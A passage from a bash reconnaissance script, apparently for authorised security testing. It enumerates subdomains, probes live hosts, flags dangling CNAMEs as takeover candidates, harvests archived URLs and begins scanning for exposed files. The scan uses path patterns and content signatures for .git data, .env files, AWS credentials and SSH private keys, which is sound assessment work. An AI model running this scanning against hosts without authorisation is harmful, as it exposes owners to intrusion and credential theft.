  log "curl fallback: probing $(count_lines "$input") hosts (max $par at a time)"
  xargs -a "$input" -P "$par" -I{} bash -c '
    h="$1"
    for scheme in https http; do
      url="$scheme://$h"
      # -f not used: we WANT 4xx/5xx bodies out so we can report the code.
      r=$(curl -sk -o /dev/null -w "%{http_code}\t%{redirect_url}" \
             --max-time 8 --connect-timeout 5 \
             -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
             -H "Accept: text/html,application/xhtml+xml,application/json,*/*" \
             "$url" 2>/dev/null)
      code=${r%%$'"'"'\t'"'"'*}
      [[ "$code" =~ ^[23][0-9][0-9]$ ]] || continue
      # Grab a title + server header cheaply (headers only when possible).
      title=$(curl -sk --max-time 6 -r 0-2048 "$url" 2>/dev/null \
              | grep -oiE "<title[^>]*>[^<]{0,80}" | head -1 \
              | sed -E "s/<title[^>]*>//i")
      srv=$(curl -skI --max-time 6 "$url" 2>/dev/null \
            | grep -iE "^server:|^x-powered-by:" | head -1 \
            | sed -E "s/^[Ss]erver: *//; s/^X-Powered-By: *//I" | tr "\n" " ")
      printf "%s [%s] [%s] [%s]\n" "$url" "$code" "${title:-}" "${srv:-}"
      break
    done
  ' _ {} >> "$out" 2>/dev/null
  return 0
}

# run_cmd <label> <command...>
# Prints its own progress messages to STDERR so that a caller may redirect
# the tool's STDOUT (e.g. `run_cmd "subfinder" subfinder ... >> raw.txt`)
# without polluting the target file with log lines. The tool's STDERR is
# appended to the session log for post-mortem debugging.
# WITHDRAWN FEATURE — RECON_CMD_TIMEOUT / RECON_LONG_TIMEOUT / RECON_DIR_TIMEOUT
# (designed and shipped 2026-11-08, removed 2026-11-15; kept here as the design
# record so the idea can be rebuilt properly rather than rediscovered.)
#
# WHAT IT WAS: a default wall-clock ceiling on every tool run_cmd started
# (RECON_CMD_TIMEOUT, 1200s), plus two ceilings for tools called outside
# run_cmd — RECON_LONG_TIMEOUT (3600s) for nuclei/nmap deep scans and
# RECON_DIR_TIMEOUT (1800s) for per-host ffuf/gobuster/dirsearch. Each call
# ran under `timeout -k 15` with `< /dev/null` on stdin; a caller-supplied
# `timeout N` was left alone so the stricter inner limit won, and rc 124
# rendered as "timed out after Ns (limit Ns) — partial output kept" with any
# output the tool produced before the cut preserved.
#
# WHY IT SOLVED A REAL PROBLEM: without it, one blocked tool froze the run
# indefinitely. The observed case was sslscan in Phase 8 — it connected to an
# IPv6 peer, wrote 69 lines, then never returned, and the parent sat in
# waitpid with no output, unable to tell a long scan from a dead one.
#
# WHY IT WAS WITHDRAWN: a single ceiling cannot express what these runtimes
# actually depend on. subfinder returns in seconds on a domain with three
# subdomains and minutes on one with forty thousand; a content-discovery
# sweep scales with the wordlist size; nuclei scales with templates × hosts.
# A fixed bound therefore cuts exactly the runs working hardest — punishing
# success — while the cheap runs sail under it. Runtime is workload, not a
# constant, so a constant is the wrong shape.
#
# WHAT REMAINS IN PLACE: per-call `timeout N` where the caller knows that
# tool's budget (subfinder 300s, amass 600s, nomore403 900s, …), and
# `--connect-timeout/--max-time` on every curl, which bounds a single request
# rather than a variable workload. The stdin detachment in run_cmd below is
# unrelated to timeouts and stayed: nothing pipes into run_cmd, and a tool
# consulting our stdin would block on a read nobody can satisfy.

# neterr_hint <stderr-file> — echo the first connectivity-failure line a tool
# printed (truncated for display), returning 0 only when one was found. This
# is what turns "exited 1, no idea why" into a named diagnosis.
neterr_hint() {
  [[ -f "$1" ]] || return 1
  local h
  h=$(grep -aiE -- "$RUN_NETWORK_SIGNATURES" "$1" 2>/dev/null | head -1 | cut -c1-140)
  [[ -n "$h" ]] || return 1
  printf '%s\n' "$h"
  return 0
}

# record_neterr <phase> <label> <hint> — append a connectivity failure to the
# run's ledger, which the report renders as its own section. Without this the
# only trace would be a line inside recon.log, where nobody reads it.
#
# Deduplicated on the whole line: a sweep calls run_cmd once per host, so an
# unreachable target would otherwise stamp the same failure down ten times.
# The phase comes from CURRENT_PHASE (set by run_phase) because run_cmd is
# deliberately phase-agnostic and usable from anywhere.
record_neterr() {
  [[ -n "${NETERR_LOG:-}" ]] || return 0
  local line
  line=$(printf '%s\t%s\t%s' "${1:-?}" "$2" "$3")
  mkdir -p "${NETERR_LOG%/*}" 2>/dev/null
  grep -qxF -- "$line" "$NETERR_LOG" 2>/dev/null || printf '%s\n' "$line" >> "$NETERR_LOG"
  return 0
}

run_cmd() {
  local label="$1"; shift
  local start end rc errf nhint
  start=$(date +%s)
  log "${MAGENTA}▶${NC} $label" >&2

  # Capture THIS tool's stderr to a scratch file instead of appending it
  # straight to $LOGFILE. $LOGFILE accumulates every phase, so judging a tool
  # by searching it can only ever produce two broken answers: it matches some
  # earlier tool's error, or it matches the label line run_cmd just printed —
  # which is exactly what the previous version did, making the "produced
  # output" branch fire regardless of whether the tool did anything at all.
  # (It also silently never fired for labels containing parentheses, such as
  # "gau (wayback URLs)", because those are ERE group syntax to grep.)
  errf=$(mktemp) || errf="/tmp/recon.cmd.$$"

  # Detach from OUR stdin. Nothing pipes into run_cmd (verified), but the
  # script's own stdin may be a TTY or a pipe holding an unread answer, and a
  # tool that consults stdin would block on a read nobody will ever satisfy.
  # (Timeout wrapping was removed — see the WITHDRAWN FEATURE block above.)
  "$@" < /dev/null 2> "$errf"
  rc=$?

  [[ -s "$errf" ]] && cat "$errf" >> "$LOGFILE"
  # Optional per-call stderr snapshot. run_cmd consumes $errf below (every
  # branch ends in `rm -f "$errf"`), so a caller that must judge the tool by
  # its own diagnostics AFTER the call — phase_screenshots, which has to tell
  # "browser never responded" apart from "nothing to capture" — asks for a
  # copy here, before any branch can delete it. No-op when unset.
  if [[ -n "${RUN_ERR_COPY:-}" ]]; then
    cat "$errf" > "$RUN_ERR_COPY" 2>/dev/null || true
  fi
  end=$(date +%s)

  if [[ $rc -eq 0 ]]; then
    rm -f "$errf"
    info "$label  ✔ ($((end-start))s)" >&2
    return 0
  fi

  # 124 = timeout(1) fired, 137 = SIGKILL. Only a caller-supplied `timeout N`
  # can produce these now (see WITHDRAWN FEATURE above). Partial output is
  # kept — the tool ran and produced what it produced before the cut, which
  # is still evidence.
  if [[ $rc -eq 124 || $rc -eq 137 ]]; then
    # A timeout is only a NETWORK timeout when the tool actually said so.
    # amass hitting its 600s budget on a large target is ordinary slowness and
    # keeps the original wording; oralyzer hanging on ReadTimeoutError for
    # every single request is an unreachable target, and must not be filed
    # next to it as the same thing.
    if nhint=$(neterr_hint "$errf"); then
      rm -f "$errf"
      record_neterr "${CURRENT_PHASE:-?}" "$label" "$nhint"
      warn "$label  ✗ NETWORK CONNECTION ERROR after $((end-start))s: $nhint" >&2
      warn "$label     could not reach target — results incomplete, not a clean zero" >&2
    else
      rm -f "$errf"
      warn "$label  ✗ timed out after $((end-start))s — partial output kept" >&2
    fi
    return "$rc"
  fi

  # Connectivity is checked BEFORE the generic failure signatures on purpose.
  # A Python tool that dies of ConnectionError prints BOTH a traceback and the
  # connection error; the traceback names the symptom, the second line is the
  # actual reason there is no data, and it is the one the report needs.
  if nhint=$(neterr_hint "$errf"); then
    rm -f "$errf"
    record_neterr "${CURRENT_PHASE:-?}" "$label" "$nhint"
    warn "$label  ✗ NETWORK CONNECTION ERROR (exit $rc, $((end-start))s): $nhint" >&2
    warn "$label     could not reach target — results incomplete, not a clean zero" >&2
    return "$rc"
  fi

  if grep -qiE -- "$RUN_FAILURE_SIGNATURES" "$errf" 2>/dev/null; then
    local hint
    hint=$(grep -aiE -- "$RUN_FAILURE_SIGNATURES" "$errf" | head -1 | cut -c1-140)
    rm -f "$errf"
    warn "$label  ✗ exited $rc: $hint" >&2
    return "$rc"
  fi

  rm -f "$errf"
  # Non-zero with no failure signature is the normal shape of "found nothing"
  # here: gotestwaf exits 1 when no WAF is detected, grep-style filters exit 1
  # on no match, several probes exit 1 when there is simply no data. The docs
  # state that exit code is not a health check, so this is recorded as
  # no-results rather than as a failure.
  #
  # Wording matters: "no diagnostics" would be wrong for a caller that wraps the
  # tool in `bash -c "... > logfile 2>&1"` — the tool DID emit diagnostics, they
  # just went to its own file, and this function's capture never saw them. What
  # we actually checked for is a failure signature in what we could capture.
  info "$label  ⚠ exited $rc with no failure signature ($((end-start))s) — treated as no results" >&2
  return 0
}

# ============================================================================
#  PHASE 1 — SUBDOMAIN ENUMERATION
# ============================================================================
phase_subdomains() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 1: SUBDOMAIN ENUMERATION ══════════${NC}"
  local SD="$OUTDIR/subdomains"
  local RAW="$SD/raw.txt"
  : > "$RAW"

  # --- Passive sources ---
  # Each source runs under `timeout` so one hung API can never stall the run.
  if [[ -n "${TOOLS[subfinder]}" ]]; then
    # NOTE: no `-o -`. On this system subfinder/nuclei treat `-` as a literal
    # FILENAME, not stdout — so `-o -` created a 7MB file named `-` in the cwd
    # on every run. subfinder already writes to stdout by default.
    run_cmd "subfinder (passive)" timeout 300 "${TOOLS[subfinder]}" -d "$TARGET" -silent -all >> "$RAW"
  fi
  if [[ -n "${TOOLS[assetfinder]}" ]]; then
    run_cmd "assetfinder" timeout 180 "${TOOLS[assetfinder]}" --subs-only "$TARGET" >> "$RAW"
  fi
  if [[ -n "${TOOLS[amass]}" ]]; then
    # amass is the slowest passive source by far: on a domain with no
    # subdomains it still walks its whole source list — we measured 4+ minutes
    # of pure walking before it returned anything. One budget for every mode,
    # chosen for amass's own workload: it enumerates a fixed source list, so
    # unlike subfinder its runtime does not scale with what it finds.
    # (A shorter `quick`-mode leash was tried and withdrawn with the rest of
    # the timeout layer — see the WITHDRAWN FEATURE note in run_cmd.)
    run_cmd "amass enum (passive)" timeout 600 "${TOOLS[amass]}" enum -passive -d "$TARGET" -silent >> "$RAW"
  fi
  if [[ -n "${TOOLS[theHarvester]}" ]]; then
    # '-b all' hangs on dead providers — use a curated, reliable source list.
    # `|| true` keeps the exit code clean when grep legitimately finds nothing.
    run_cmd "theHarvester" timeout 240 bash -c "theHarvester -d $TARGET -b bing,duckduckgo,crtsh,virustotal,hackertarget 2>/dev/null | grep -oiE '[a-zA-Z0-9._-]+\.$TARGET' >> $RAW; true"
  fi

  # --- Wayback / archived ---
  # Each archive source keeps its own limit, chosen for that source: gau and
  # waybackurls hit different backends with different latencies, and waymore
  # fans out across several archives. (A shared mode-dependent ceiling was
  # tried and withdrawn — see the WITHDRAWN FEATURE note in run_cmd.)
  if [[ -n "${TOOLS[gau]}" ]]; then
    run_cmd "gau (wayback URLs)" timeout 240 bash -c "echo $TARGET | ${TOOLS[gau]} --threads 5 2>/dev/null | sed -E 's|https?://||; s|[/:].*||' | grep -F .$TARGET >> $RAW"
  fi
  if [[ -n "${TOOLS[waybackurls]}" ]]; then
    run_cmd "waybackurls" timeout 240 bash -c "echo $TARGET | ${TOOLS[waybackurls]} 2>/dev/null | sed -E 's|https?://||; s|[/:].*||' | grep -F .$TARGET >> $RAW"
  fi
  if [[ -n "${TOOLS[waymore]}" ]]; then
    run_cmd "waymore" timeout 300 bash -c "${TOOLS[waymore]} -i $TARGET -mode U 2>/dev/null | sed -E 's|https?://||; s|[/:].*||' | grep -F .$TARGET >> $RAW"
  fi

  # --- crt.sh (always works, no API key) ---
  run_cmd "crt.sh (certificate transparency)" timeout 120 bash -c \
    "curl -s --max-time 110 'https://crt.sh/?q=%25.$TARGET&output=json' | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//g' >> $RAW"

  # --- recon-ng (certificate transparency, keyless module) -------------------
  # Two non-obvious facts, both found by running it rather than trusting docs:
  #   * v5 removed `-m/-o/-x`. The ONLY headless entry point is `-r <file>`.
  #   * `use` is not a command in v5 — it is `modules load`.
  # Running `use` silently prints "Invalid command" and the script continues,
  # which is how this used to be detected as installed while doing nothing.
  if [[ -n "${TOOLS[recon-ng]}" ]]; then
    local RNGBUF="$OUTDIR/scan/recon-ng.rc"
    mkdir -p "$OUTDIR/scan"
    cat > "$RNGBUF" <<RNGEOF
modules load recon/domains-hosts/certificate_transparency
options set SOURCE $TARGET
options set TIMEOUT 30
run
exit
RNGEOF
    run_cmd "recon-ng (certificate transparency)" timeout 300 \
      bash -c "${TOOLS[recon-ng]} -r '$RNGBUF' --no-analytics --no-version 2>/dev/null \
        | grep -oiE '[a-zA-Z0-9._-]+\.$TARGET' >> '$RAW'; true"
  fi

  # --- Deduplicate ---
  if [[ -s "$RAW" ]]; then
    sort -u "$RAW" | grep -vE '^$|^www\.www\.' > "$SD/subdomains.txt"
    local count=$(count_lines "$SD/subdomains.txt")
    info "Found $count unique subdomains"
  else
    err "No subdomains found!"
    touch "$SD/subdomains.txt"
  fi

  # --- Scope filter ---------------------------------------------------------
  # This is THE choke point for rules-of-engagement. Every later phase
  # (probing, port scan, dir brute, origin hunting, screenshots) reads from the
  # file produced here, so filtering once, before any request is made, is what
  # keeps the whole run inside scope. Filtering later would still leave the
  # outbound probe traffic from Phase 2 out of scope.
  if [[ -s "$SD/subdomains.txt" && "$SCOPE_ACTIVE" == "1" ]]; then
    filter_scope "$SD/subdomains.txt" "$SD/subdomains.scoped"
    mv -f "$SD/subdomains.scoped" "$SD/subdomains.txt"
    info "After scope filter: $(count_lines "$SD/subdomains.txt") subdomains"
  fi

  # --- DNS resolution + validation ---
  if [[ -n "${TOOLS[dnsx]}" ]]; then
    run_cmd "dnsx (resolve)" "${TOOLS[dnsx]}" -l "$SD/subdomains.txt" -silent -resp -o "$SD/dnsx.txt"
    [[ -f "$SD/dnsx.txt" ]] && awk '{print $1}' "$SD/dnsx.txt" | sort -u > "$SD/resolved.txt"
  else
    log "dnsx missing — falling back to parallel dig"
    : > "$SD/resolved.txt"
    if [[ -s "$SD/subdomains.txt" ]]; then
      local subcount
      subcount=$(count_lines "$SD/subdomains.txt")
      if (( subcount > 5000 )); then
        warn "$subcount subdomains and no dnsx — install it for 50x faster resolution:"
        warn "  go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest"
      fi
      # Resolve with wide parallelism: dig is single-lookup-bound, so
      # THREADS is too conservative for tens of thousands of names.
      local dig_par=$(( THREADS * 4 ))
      (( dig_par > 100 )) && dig_par=100
      xargs -a "$SD/subdomains.txt" -P "$dig_par" -I{} \
        bash -c 'dig +short +time=2 +tries=1 "$1" A 2>/dev/null | grep -qE "^[0-9]" && echo "$1"' _ {} \
        > "$SD/resolved.txt" 2>/dev/null
      sort -u "$SD/resolved.txt" -o "$SD/resolved.txt"
    fi
  fi
  local rc=$(count_lines "$SD/resolved.txt")
  info "Resolved: $rc hosts"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "subdomains"
}

# ============================================================================
#  PHASE 2 — HTTP PROBING
# ============================================================================
phase_probe() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 2: HTTP PROBING ══════════${NC}"
  local SD="$OUTDIR/subdomains"
  local LIVE="$OUTDIR/live/live.txt"
  local input="$SD/resolved.txt"

  # Pre-create ALL downstream inputs so no later phase ever sees a missing
  # file (that is what produced "awk: fatal: cannot open file" earlier).
  : > "$LIVE"
  : > "$OUTDIR/live/urls.txt"
  : > "$OUTDIR/live/ips.txt"
  : > "$OUTDIR/live/tech_summary.txt"

  # Fallback: if resolved empty, probe root domain
  [[ -s "$input" ]] || echo "$TARGET" > "$input"

  if [[ -n "${TOOLS[httpx]}" ]]; then
    run_cmd "httpx (probe)" "${TOOLS[httpx]}" -l "$input" -silent -status-code -title -tech-detect \
      -web-server -ip -follow-redirects -threads "$THREADS" -o "$LIVE"
  else
    # Degraded mode: keep the pipeline alive instead of aborting Phases 3-10.
    err "ProjectDiscovery httpx unavailable — using curl fallback"
    warn "  install it: go install github.com/projectdiscovery/httpx/cmd/httpx@latest"
    warn "  fallback has no tech-detect/title/IP and is much slower"
    curl_probe "$input" "$LIVE"
  fi

  # Extract just the URL column. Guard: if probing failed, $LIVE is empty and
  # we must not continue as if we had results.
  first_col "$LIVE" | sort -u > "$OUTDIR/live/urls.txt"
  local lc
  lc=$(count_lines "$OUTDIR/live/urls.txt")

  if (( lc == 0 )); then
    err "Probing produced no live hosts — downstream phases will have no input"
    warn "Possible causes: no internet, DNS resolution failed, or wrong httpx binary"
    return 1
  fi
  info "Live HTTP hosts: $lc"

  # Save IPs for port scanning later
  last_col "$LIVE" | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$' | sort -u > "$OUTDIR/live/ips.txt"
  # Without httpx there is no IP column — resolve them ourselves, or nmap
  # in Phase 7 would silently receive an empty target list.
  if [[ ! -s "$OUTDIR/live/ips.txt" ]]; then
    log "Resolving IPs manually for port scanning..."
    first_col "$LIVE" | sed 's|https\?://||; s|[:/].*||' | sort -u \
      | xargs -P "$THREADS" -I{} bash -c 'dig +short +time=2 +tries=1 "$1" A 2>/dev/null | grep -E "^[0-9]+\." | head -1' _ {} \
      | sort -u > "$OUTDIR/live/ips.txt"
  fi

  # --- Tech stack summary ---
  log "Extracting technologies..."
  # Covers frameworks/runtimes AND the CDN/WAF/hosting layer that shows up in
  # the `Server:` column (Cloudflare, Fastly, Vercel...). The original list
  # omitted those entirely, which is why tech_summary came back empty for a
  # Cloudflare-fronted host.
  grep -oiE '(php|asp|aspx|jsp|python|django|flask|ruby|rails|node|nginx|openresty|apache|caddy|litespeed|iis|tomcat|jetty|wordpress|joomla|drupal|laravel|symfony|react|angular|vue|jquery|bootstrap|docker|kubernetes|jenkins|gitlab|grafana|kibana|elastic|spring|struts|express|next|nuxt|svelte|cloudflare|fastly|akamai|varnish|vercel|netlify|surge|aws|azure|gcp|google cloud|digitalocean|sucuri|imperva|incapsula|modsecurity|bigip|f5|wp engine|pantheon)' \
    "$LIVE" 2>/dev/null | tr '[:upper:]' '[:lower:]' | sort | uniq -c | sort -rn > "$OUTDIR/live/tech_summary.txt"
  [[ -s "$OUTDIR/live/tech_summary.txt" ]] && head -20 "$OUTDIR/live/tech_summary.txt"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "probe"
}

# ============================================================================
#  PHASE 3 — SUBDOMAIN TAKEOVER  (CNAME-based, with dangling detection)
# ============================================================================
# The old version grepped live/urls.txt for provider brand names. That can
# only ever match if the TARGET's own hostname contains the word "shopify" —
# it never looked at the DNS record that actually determines takeover. The two
# records this target really has (books → shops.myshopify.com,
# delivery → eapi.sslind.netcorecloud.net) were invisible to it.
#
# Takeover needs three things at once:
#   1. the name CNAMEs to a third-party provider,
#   2. that provider's service is unclaimed / no longer points back,
#   3. the provider still answers for unclaimed resources.
# (1) and (2) are cheap and definitive from DNS alone, so they are decided
# here. (3) is response fingerprinting: nuclei's takeover templates do it when
# available, and the row is labelled NEEDS-FINGERPRINT rather than asserted.
PROVIDER_CNAME_RE='github\.io|github\.com|gitlab\.io|herokuapp\.com|heroku\.com|azurewebsites\.net|trafficmanager\.net|blob\.core\.windows\.net|cloudfront\.net|amazonaws\.com|myshopify\.com|shopify\.com|bigcommerce\.com|fastly\.net|pantheonsite\.io|wpengine\.com|wp\.com|wordpress\.com|kinsta|zendesk\.com|ghost\.io|uservoice\.com|statuspage\.io|bitbucket\.io|gitbook\.io|netlify\.com|netlify\.app|vercel\.app|vercel\.com|readme\.io|fly\.dev|render\.com|railway\.app|webflow\.io|cargo\.site|neocities\.org|unbounce\.com|campaignmonitor\.com|branch\.io|intercom\.help|helpjuice\.com|helpscout\.net|cargocollective\.com|feedpress\.me|proposify\.biz|teamwork\.com|getbase\.com|desk\.com|tictail\.com|wishpond\.com|worksighted\.com|mashery\.com|pingdom\.net|checkfront\.com|apigee\.com|strikingly\.com|squarespace\.com|wix\.com|weebly\.com|zohosites\.com|smugmug\.com|tumblr\.com|surge\.sh|ngrok\.io|trychameleon\.com|freshdesk\.com|sentry\.io|netcorecloud|firebaseapp\.com|web\.app|appspot\.com|force\.com|hs-sites\.com|demandware|sitecore\.net'

phase_takeover() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 3: TAKEOVER CHECK ══════════${NC}"
  local LIVE="$OUTDIR/live/urls.txt"
  local OUT="$OUTDIR/vulns/takeover_candidates.txt"
  local DANG="$OUTDIR/vulns/dangling_cnames.txt"
  : > "$OUT"; : > "$DANG"; : > "$OUTDIR/vulns/cname_map.txt" 2>/dev/null

  # Hostnames to test: whatever resolved, falling back to the live URLs.
  local HOSTS="$OUTDIR/scan/takeover_hosts.txt"
  mkdir -p "$OUTDIR/scan"
  : > "$HOSTS"
  local src="" cand
  for cand in "$OUTDIR/subdomains/resolved.txt" "$OUTDIR/subdomains/subdomains.txt" "$LIVE"; do
    if [[ -s "$cand" ]]; then
      sed -E 's|^[a-zA-Z]+://||; s|[:/].*||' "$cand" | grep -v '^$' | sort -u >> "$HOSTS"
      src="$cand"
      break
    fi
  done
  if [[ ! -s "$HOSTS" ]]; then
    phase_skip "takeover" "no resolved hosts"
    return 0
  fi
  info "checking $(count_lines "$HOSTS") hostname(s) for provider CNAMEs (from ${src##*/})"

  # --- 1. resolve the actual CNAME -----------------------------------------
  local n=0 dangling=0 provider=0 unrecognised=0
  local h cname target a
  while read -r h; do
    [[ -z "$h" ]] && continue
    # The CNAME the NAME points at — not the A record of the name itself.
    cname=$(dig +short +time=3 +tries=1 CNAME "$h" 2>/dev/null | sed 's/\.$//' | head -1)
    [[ -z "$cname" ]] && continue
    n=$((n + 1))
    printf '%s\t%s\n' "$h" "$cname" >> "$OUTDIR/vulns/cname_map.txt"

    if ! printf '%s' "$cname" | grep -qiE "$PROVIDER_CNAME_RE"; then
      # A CNAME to an unrecognised target is recorded for completeness but is
      # not a takeover candidate — padding the findings with it would destroy
      # the precision this phase exists to provide.
      unrecognised=$((unrecognised + 1))
      printf 'CNAME\tNOT-PROVIDER\t%s -> %s\n' "$h" "$cname" >> "$OUT"
      continue
    fi
    provider=$((provider + 1))

    # --- 2. is the target actually claimed? --------------------------------
    # A CNAME whose target has no A/AAAA anywhere is the classic dangling
    # record: the provider no longer serves anything under that name.
    a=$(dig +short +time=3 +tries=1 A "$cname" 2>/dev/null | head -1)
    [[ -z "$a" ]] && a=$(dig +short +time=3 +tries=1 AAAA "$cname" 2>/dev/null | head -1)
    if [[ -z "$a" ]]; then
      dangling=$((dangling + 1))
      printf 'TAKEOVER\tDANGLING\t%s -> %s (target has no A/AAAA)\n' "$h" "$cname" >> "$OUT"
      printf '%s -> %s\n' "$h" "$cname" >> "$DANG"
    else
      # Resolves: either the resource is claimed (no issue) or the provider
      # serves an unclaimed placeholder. Only response fingerprinting can
      # separate those, so say exactly that instead of guessing.
      printf 'TAKEOVER\tNEEDS-FINGERPRINT\t%s -> %s (resolves to %s)\n' "$h" "$cname" "$a" >> "$OUT"
    fi
  done < "$HOSTS"

  # --- 3. provider fingerprinting, when nuclei can do it --------------------
  local nuk_out="$OUTDIR/vulns/nuclei_takeover.txt"
  : > "$nuk_out"
  if [[ -n "${TOOLS[nuclei]:-}" && -s "$LIVE" ]]; then
    local tdir tcount
    tdir=$(find_nuclei_templates || true)
    if [[ -n "$tdir" ]]; then
      tcount=$("${TOOLS[nuclei]}" -t "$tdir" -tl 2>/dev/null | awk '/\.ya?ml$/ { c++ } END { print c + 0 }')
      if [[ "$tcount" -gt 0 ]]; then
        log "Fingerprinting takeover responses with nuclei (-tags takeover)..."
        "${TOOLS[nuclei]}" -l "$LIVE" -t "$tdir" -tags takeover -nc -silent \
          -o "$nuk_out" >> "$OUTDIR/logs/nuclei.log" 2>&1
        local nk=$(count_lines "$nuk_out")
        if [[ "$nk" -gt 0 ]]; then
          err "nuclei reports $nk takeover candidate(s):"
          head -10 "$nuk_out" | sed 's/^/    /'
        fi
      fi
    fi
  fi

  local tc=$(count_lines "$OUT")
  if [[ "$dangling" -gt 0 ]]; then
    err "$dangling DANGLING CNAME(s) — takeover likely:"
    grep -P '\tDANGLING\t' "$OUT" | sed 's/^/    /'
  fi
  if [[ "$tc" -gt 0 ]]; then
    info "Takeover records: $tc  ($provider to a known provider, $dangling dangling, $unrecognised not-a-provider)"
    info "  list: vulns/takeover_candidates.txt   CNAME map: vulns/cname_map.txt"
  else
    info "No provider CNAMEs on $(count_lines "$HOSTS") hosts ($n CNAMEs seen)"
  fi

  phase_done "takeover"
}

# ============================================================================
#  PHASE 4 — URL DISCOVERY (wayback + crawling)
# ============================================================================
phase_urls() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 4: URL DISCOVERY ══════════${NC}"
  local OUT="$OUTDIR/urls"
  mkdir -p "$OUT"
  local ALL="$OUT/all_urls.txt"
  : > "$ALL"

  # Wayback machine
  if [[ -n "${TOOLS[gau]}" ]]; then
    run_cmd "gau (all URLs)" bash -c "echo $TARGET | ${TOOLS[gau]} --threads 5 2>/dev/null >> $ALL"
  fi
  if [[ -n "${TOOLS[waybackurls]}" ]]; then
    run_cmd "waybackurls" bash -c "echo $TARGET | ${TOOLS[waybackurls]} 2>/dev/null >> $ALL"
  fi

  # Crawler
  if [[ -n "${TOOLS[katana]}" ]]; then
    # No `-o -` here either — same literal-filename trap as subfinder above.
    # katana writes findings to stdout by default.
    run_cmd "katana (crawl)" timeout 300 "${TOOLS[katana]}" -u "https://$TARGET" -d 3 -silent >> "$ALL"
  elif [[ -n "${TOOLS[gospider]}" ]]; then
    run_cmd "gospider" bash -c "echo $TARGET | ${TOOLS[gospider]} -s https://$TARGET -d 2 -c 5 2>/dev/null | grep -oE 'https?://[^ ]+' >> $ALL"
  elif [[ -n "${TOOLS[hakrawler]}" ]]; then
    run_cmd "hakrawler" bash -c "echo $TARGET | ${TOOLS[hakrawler]} -d 2 2>/dev/null >> $ALL"
  fi

  sort -u "$ALL" -o "$ALL"

  # --- Scope filter ---------------------------------------------------------
  # gau/waybackurls/katana return URLs observed across the whole archive —
  # including hosts from entirely different domains that happened to be
  # referenced. Phases 5, 6, 12, 13 and 14 all consume this file, so filtering
  # here keeps their traffic in scope too.
  if [[ "$SCOPE_ACTIVE" == "1" ]]; then
    filter_scope "$ALL" "$ALL.scoped"
    mv -f "$ALL.scoped" "$ALL"
    info "After scope filter: $(count_lines "$ALL") URLs"
  fi

  local uc=$(count_lines "$ALL")
  info "Total unique URLs: $uc"

  # Extract interesting files
  grep -iE '\.(php|asp|aspx|jsp|json|xml|bak|old|txt|env|git|svn|zip|tar\.gz|sql|db|log|config|conf|ini|yml|yaml|key|pem|crt|htaccess|htpasswd|aws|gitconfig)(\?|$)' \
    "$ALL" | sort -u > "$OUT/interesting_files.txt"
  info "Interesting files: $(count_lines "$OUT/interesting_files.txt")"

  # Parameters
  grep -oE '\?[a-zA-Z0-9_-]+=' "$ALL" | sed 's/^?//; s/=$//' | sort -u > "$OUT/parameters.txt"
  info "Parameters found: $(count_lines "$OUT/parameters.txt")"

  # JS files
  grep -iE '\.js($|\?| )' "$ALL" | sort -u > "$OUT/js_files.txt"
  info "JS files: $(count_lines "$OUT/js_files.txt")"

  # API endpoints
  grep -iE '(api|v1|v2|v3|graphql|rest|endpoint|swagger|openapi|json)' "$ALL" | sort -u > "$OUT/api_endpoints.txt"
  info "API-ish endpoints: $(count_lines "$OUT/api_endpoints.txt")"

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "urls"
}

# ============================================================================
#  PHASE 5 — SECRET / SENSITIVE FILE SCAN  (baseline + content validated)
# ============================================================================
# What the first version got wrong, and why each part of this one exists:
#
#   * `curl -sk -o /dev/null -w '%{http_code]'` recorded ONLY the status of the
#     FIRST hop. On 8 hosts every sensitive path returned 302 — but that 302
#     was non-www→www canonicalisation (Location kept the path verbatim), and
#     after following it the claimed paths returned 404 byte-identical to a
#     nonsense control. So 769 "findings" were a redirect we never followed.
#   * 3xx/403 were counted as hits with no idea whether the server answers
#     that way for EVERY path. Now each host gets a control request first.
#   * The body was never inspected. `majormatrix` is an SPA returning 200 +
#     the same 18,663-byte index.html for `/etc/passwd`, `/.env`, `/adminer.php`
#     and for `zzz-control-9x7q2` alike — 86 findings that are one page.
#
# So every path is now judged THREE ways:
#   1. control comparison — is this response special at all?
#   2. redirect follow    — where does it actually land?
#   3. content signature  — does the body look like the file it claims to be?
#
# Output is split so the headline count means something:
#   vulns/sensitive_files.txt            CONFIRMED / REVIEW / DENIED / AUTH
#   vulns/public_files.txt               verified but public by design
#   vulns/sensitive_files.rejected.txt   every drop, WITH the reason
#
# secrets_body_is_html <file> — 0 when the body is HTML (the SPA-catch-all
# giveaway for paths whose real content is never HTML).
secrets_body_is_html() {
  [[ -s "$1" ]] || return 1
  grep -qiE '<!doctype[[:space:]]+html|<html[[:space:]>]' "$1" 2>/dev/null
}

# secrets_signature <path> <body> — print "<LABEL>" and return 0 when the body
# carries the content of the file the path names. Nothing else qualifies as
# CONFIRMED. Keep patterns tight: they are what stands between a real .env and
# a minified JS file that merely contains `token:`.
secrets_signature() {
  local path="$1" f="$2"
  [[ -s "$f" ]] || return 1
  case "$path" in
    */.git/HEAD)        grep -qaE '^(ref: refs/heads/|[0-9a-f]{40}[[:space:]]*$)' "$f" && { echo "git HEAD (refs)"; return 0; } ;;
    */.git/config)      grep -qaE 'repositoryformatversion|^\[core\]' "$f" && { echo "git config"; return 0; } ;;
    */.svn/entries)     grep -qaE '^(dir|[0-9]+)$' "$f" && { echo "svn entries"; return 0; } ;;
    */.env|*/.env.*)    [[ $(grep -cE '^[A-Za-z_][A-Za-z0-9_]*[[:space:]]*=' "$f" 2>/dev/null) -ge 2 ]] \
                          && { echo "dotenv KEY=VALUE lines"; return 0; } ;;
    */.aws/credentials) grep -qa 'aws_access_key_id' "$f" && grep -qa '\[default\]' "$f" && { echo "AWS credentials"; return 0; } ;;
    *id_rsa*|*id_dsa*|*id_ecdsa*|*id_ed25519*)
